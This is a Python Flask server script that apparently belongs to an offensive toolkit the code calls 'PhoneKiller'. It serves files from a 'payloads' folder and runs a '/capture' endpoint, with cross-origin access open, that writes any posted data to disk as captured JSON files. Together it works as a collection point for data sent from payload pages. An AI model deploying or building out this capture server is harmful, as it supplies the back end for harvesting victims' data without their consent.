#!/usr/bin/env python3

import os
import sys
import threading
import socket
import json
import time

# Add parent directory to path
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from flask import Flask, send_from_directory, request, jsonify
from flask_cors import CORS

class CommandServer:
    def __init__(self, port=8080):
        self.port = port
        self.app = Flask(__name__, static_folder="../payloads/www", template_folder="../payloads/www")
        CORS(self.app)
        self.setup_routes()
        self.capture_count = 0
        
    def setup_routes(self):
        @self.app.route('/')
        def index():
            try:
                return send_from_directory("../payloads/www", "index.html")
            except:
                return "PhoneKiller Server Running", 200
        
        @self.app.route('/capture', methods=['POST', 'GET'])
        def capture():
            if request.method == 'POST':
                data = request.get_json() or request.form.to_dict()
                if data:
                    filename = f"output/captured/data_{int(time.time())}.json"
                    os.makedirs("output/captured", exist_ok=True)
                    with open(filename, 'w') as f:
                        json.dump(data, f, indent=2)
                    self.capture_count += 1
                    print(f"[+] Captured data saved to {filename}")
                return "OK", 200
            return jsonify({"status": "ready", "captures": self.capture_count})
        
        @self.app.route('/status')
        def status():
            return jsonify({
                "status": "active", 
                "captures": self.capture_count,
                "uptime": time.time()
            })
        
        @self.app.route('/ping')
        def ping():
            return "pong", 200
    
    def start(self):
        host = '0.0.0.0'
        local_ip = self.get_local_ip()
        print(f"[+] Server started on http://{local_ip}:{self.port}")
        print(f"[+] Local access: http://127.0.0.1:{self.port}")
        self.app.run(host=host, port=self.port, threaded=True, debug=False)
    
    def get_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(('8.8.8.8', 1))
            ip = s.getsockname()[0]
        except:
            ip = '127.0.0.1'
        finally:
            s.close()
        return ip

def start_server_in_thread(port=8080):
    server = CommandServer(port)
    thread = threading.Thread(target=server.start, daemon=True)
    thread.start()
    return server